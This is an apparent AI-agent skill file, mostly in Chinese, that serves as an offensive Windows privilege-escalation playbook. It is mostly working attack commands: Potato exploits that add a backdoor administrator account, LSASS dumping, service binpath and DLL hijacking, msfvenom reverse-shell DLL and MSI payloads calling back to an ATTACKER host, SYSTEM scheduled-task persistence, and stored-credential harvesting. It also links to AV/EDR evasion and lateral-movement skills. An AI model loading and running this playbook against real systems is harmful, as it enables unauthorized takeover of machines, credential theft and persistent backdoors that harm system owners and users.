---
name: windows-privilege-escalation
description: >-
  Windows 本地权限提升手册。当你已在 Windows 上获得低权限 shell 访问，需要通过 token 滥用、Potato 漏洞利用、服务配置错误、DLL 劫持、UAC 绕过或注册表自启动项进行提权时使用。
---

# SKILL: Windows 本地权限提升 — 专家攻击手册

> **AI 加载指令**：专家级 Windows 提权技术。涵盖 token 操纵、Potato 家族、服务配置错误、DLL 劫持、AlwaysInstallElevated、计划任务滥用、注册表自启动项以及命名管道模拟。基础模型容易遗漏微妙的权限前提以及特定操作系统版本的限制。

## 0. 相关路由

深入之前，考虑加载：

- [windows-lateral-movement](../windows-lateral-movement/SKILL.md) — 提权后对其他主机进行 pivoting
- [windows-av-evasion](../windows-av-evasion/SKILL.md) — 当 AV/EDR 阻止你的提权工具时
- [active-directory-kerberos-attacks](../active-directory-kerberos-attacks/SKILL.md) — 当主机已加入域且你需要 AD 级提权时
- [active-directory-acl-abuse](../active-directory-acl-abuse/SKILL.md) — 通过 ACL 配置错误进行域权限提升

### 高级参考

当你需要以下内容时，也请加载 [TOKEN_POTATO_TRICKS.md](./TOKEN_POTATO_TRICKS.md)：
- 详细的 Potato 家族对比（JuicyPotato → GodPotato 演进）
- 特定操作系统版本的漏洞利用选择
- 各变体所需的权限与协议细节

当你需要以下内容时，也请加载 [UAC_BYPASS_METHODS.md](./UAC_BYPASS_METHODS.md)：
- UAC 绕过技术矩阵（fodhelper、eventvwr、sdclt 等）
- 自动提升二进制滥用
- 伪造受信任目录技巧

---

## 1. 枚举清单

### 系统上下文

```cmd
whoami /all                        & REM Current user, groups, privileges
systeminfo                         & REM OS version, hotfixes, architecture
hostname                           & REM Machine name
net user %USERNAME%                & REM Group memberships
```

### Token 权限（关键）

```cmd
whoami /priv
```

| 权限 | 提权路径 |
|---|---|
| `SeImpersonatePrivilege` | Potato 家族漏洞利用（§2） |
| `SeAssignPrimaryTokenPrivilege` | Token 操纵、Potato 变体 |
| `SeDebugPrivilege` | 转储 LSASS，注入 SYSTEM 进程 |
| `SeBackupPrivilege` | 读取任意文件（SAM/SYSTEM/NTDS.dit） |
| `SeRestorePrivilege` | 写入任意文件（DLL 劫持、服务二进制） |
| `SeTakeOwnershipPrivilege` | 取得任意对象的所有权 |
| `SeLoadDriverPrivilege` | 加载有漏洞的内核驱动 → 内核漏洞利用 |

### 服务与计划任务

```cmd
sc query state= all                & REM All services
wmic service get name,displayname,pathname,startmode | findstr /i "auto"
schtasks /query /fo LIST /v        & REM Verbose scheduled task list
```

### 已安装软件与补丁

```cmd
wmic product get name,version
wmic qfe list                      & REM Installed patches
```

### 网络与凭据

```cmd
netstat -ano                       & REM Listening ports + PIDs
cmdkey /list                       & REM Stored credentials
dir C:\Users\*\AppData\Local\Microsoft\Credentials\*
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul
```

---

## 2. TOKEN 操纵与 POTATO 漏洞利用

### SeImpersonatePrivilege 滥用

服务账户（IIS AppPool、MSSQL 等）通常持有 `SeImpersonatePrivilege`。这使你可以模拟呈现给你的任意 token。

| 工具 | 支持的系统 | 协议 | 备注 |
|---|---|---|---|
| **JuicyPotato** | Win7–Server2016 | COM/DCOM | 需要有效 CLSID；在 Server2019+ 上已修补 |
| **RoguePotato** | Server2019+ | OXID resolver 重定向 | 需要在 135 端口上有受控机器 |
| **PrintSpoofer** | Win10/Server2016-2019 | 通过 Print Spooler 的命名管道 | 简单、快速；Spooler 必须运行 |
| **SweetPotato** | 广泛 | COM + Print + EFS | 组合多种技术 |
| **GodPotato** | Win8–Server2022 | DCOM RPCSS | 在最新修补的系统上可用 |

```cmd
# PrintSpoofer (simplest for modern systems)
PrintSpoofer64.exe -i -c "cmd /c whoami"

# GodPotato (broadest compatibility)
GodPotato.exe -cmd "cmd /c net user hacker P@ss123 /add && net localgroup administrators hacker /add"

# JuicyPotato (legacy systems)
JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c whoami" -t * -c {CLSID}
```

### SeDebugPrivilege 滥用

```powershell
# Dump LSASS (if SeDebugPrivilege is enabled)
procdump -ma lsass.exe lsass.dmp

# Or migrate into a SYSTEM process
# Meterpreter: migrate to winlogon.exe / services.exe
```

---

## 3. 服务配置错误

### 未加引号的服务路径

```cmd
# Find unquoted paths with spaces
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\" | findstr /i /v """
```

如果路径为 `C:\Program Files\My App\service.exe`，Windows 会依次尝试：
1. `C:\Program.exe`
2. `C:\Program Files\My.exe`
3. `C:\Program Files\My App\service.exe`

将恶意二进制放置在第一个可写位置。

### 弱服务权限

```cmd
# Check service ACL with accesschk (Sysinternals)
accesschk64.exe -wuvc * /accepteula
# Look for: SERVICE_CHANGE_CONFIG, SERVICE_ALL_ACCESS
```

```cmd
# Reconfigure service to run attacker binary
sc config vuln_svc binpath= "C:\temp\rev.exe"
sc stop vuln_svc
sc start vuln_svc
```

### 可写的服务二进制

```cmd
# Check if current user can write to the service binary path
icacls "C:\Program Files\VulnApp\service.exe"
# (F) = Full, (M) = Modify, (W) = Write → replace binary
```

---

## 4. DLL 劫持

### DLL 搜索顺序（标准）

1. 可执行文件所在目录
2. `C:\Windows\System32`
3. `C:\Windows\System`
4. `C:\Windows`
5. 当前目录
6. `%PATH%` 中的目录

### 利用

```cmd
# Find missing DLLs (use Process Monitor)
# Filter: Result=NAME NOT FOUND, Path ends with .dll

# Compile malicious DLL
# msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f dll > evil.dll

# Place in writable directory that comes before the real DLL location
```

### 已知的 Phantom DLL 目标

| 应用程序 | 缺失的 DLL | 投放位置 |
|---|---|---|
| 各类 .NET 应用 | `profapi.dll` | 应用目录 |
| Windows 服务 | `wlbsctrl.dll` | `%PATH%` 中的可写目录 |
| 第三方更新程序 | `VERSION.dll` | 应用目录 |

---

## 5. ALWAYSINSTALLELEVATED

```cmd
# Check both registry keys — BOTH must be set to 1
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

```cmd
# Generate MSI payload
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f msi > evil.msi
msiexec /quiet /qn /i evil.msi
```

---

## 6. 计划任务滥用

```cmd
# Enumerate tasks with writable scripts or missing binaries
schtasks /query /fo LIST /v | findstr /i "Task To Run\|Run As User\|Schedule Type"

# Check permissions on task binary
icacls "C:\path\to\task\binary.exe"

# If writable: replace binary, wait for task execution
# If missing: place your binary at the expected path
```

### 通过 PowerShell 创建计划任务

```powershell
# If you can create tasks (unlikely from low priv, useful post-UAC-bypass)
$action = New-ScheduledTaskAction -Execute "C:\temp\rev.exe"
$trigger = New-ScheduledTaskTrigger -AtLogon
Register-ScheduledTask -TaskName "Updater" -Action $action -Trigger $trigger -User "SYSTEM"
```

---

## 7. 注册表自启动项

```cmd
# Check writable autorun locations
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce

# Check permissions with accesschk
accesschk64.exe -wvu "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /accepteula
```

如果某个自启动项指向可写路径 → 替换二进制或注入新的条目。

---

## 8. 命名管道模拟

```powershell
# Service account creates a named pipe, tricks a SYSTEM process into connecting
# The connecting client's token is then impersonated

# PrintSpoofer leverages this with the Print Spooler:
PrintSpoofer64.exe -i -c powershell.exe
```

自定义命名管道服务器（需要 SeImpersonatePrivilege）：
```powershell
# Create pipe → coerce SYSTEM connection → ImpersonateNamedPipeClient() → SYSTEM token
```

---

## 9. 自动化工具

| 工具 | 用途 | 命令 |
|---|---|---|
| **winPEAS** | 全面的 Windows 枚举 | `winPEASx64.exe` |
| **PowerUp** | 服务/DLL/注册表配置错误检查 | `Invoke-AllChecks` |
| **Seatbelt** | 面向安全的主机调查 | `Seatbelt.exe -group=all` |
| **SharpUp** | PowerUp 检查的 C# 移植版 | `SharpUp.exe audit` |
| **PrivescCheck** | PowerShell 提权检查器 | `Invoke-PrivescCheck` |
| **BeRoot** | 常见配置错误发现器 | `beRoot.exe` |

---

## 10. 权限提升决策树

```
Low-privilege shell on Windows
│
├── whoami /priv → SeImpersonatePrivilege?
│   ├── Yes → Potato family (§2)
│   │   ├── Server2019+/Win11 → GodPotato or PrintSpoofer
│   │   ├── Server2016/Win10 → PrintSpoofer or SweetPotato
│   │   └── Older → JuicyPotato (need CLSID)
│   └── SeDebugPrivilege? → LSASS dump / process injection
│
├── Service misconfigurations?
│   ├── Unquoted path with spaces + writable dir? → binary plant (§3)
│   ├── SERVICE_CHANGE_CONFIG on service? → reconfigure binpath (§3)
│   └── Writable service binary? → replace executable (§3)
│
├── DLL hijacking opportunity?
│   ├── Missing DLL in search path? → plant malicious DLL (§4)
│   └── Writable directory in %PATH%? → DLL plant (§4)
│
├── AlwaysInstallElevated set?
│   └── Both HKLM+HKCU = 1 → MSI payload (§5)
│
├── Scheduled task abuse?
│   ├── Task runs as SYSTEM with writable binary? → replace (§6)
│   └── Task references missing binary? → plant binary (§6)
│
├── Registry autorun writable?
│   └── Writable binary path → replace on next login/reboot (§7)
│
├── UAC bypass needed? (medium integrity → high integrity)
│   └── Load UAC_BYPASS_METHODS.md
│
├── Stored credentials?
│   ├── cmdkey /list → runas /savecred
│   ├── Autologon in registry? → plaintext creds
│   └── WiFi passwords, browser creds, DPAPI
│
└── None of the above?
    ├── Run winPEAS for comprehensive scan
    ├── Check internal services (netstat -ano)
    ├── Look for sensitive files (unattend.xml, web.config, *.config)
    └── Check for kernel exploits (systeminfo → Windows Exploit Suggester)
```
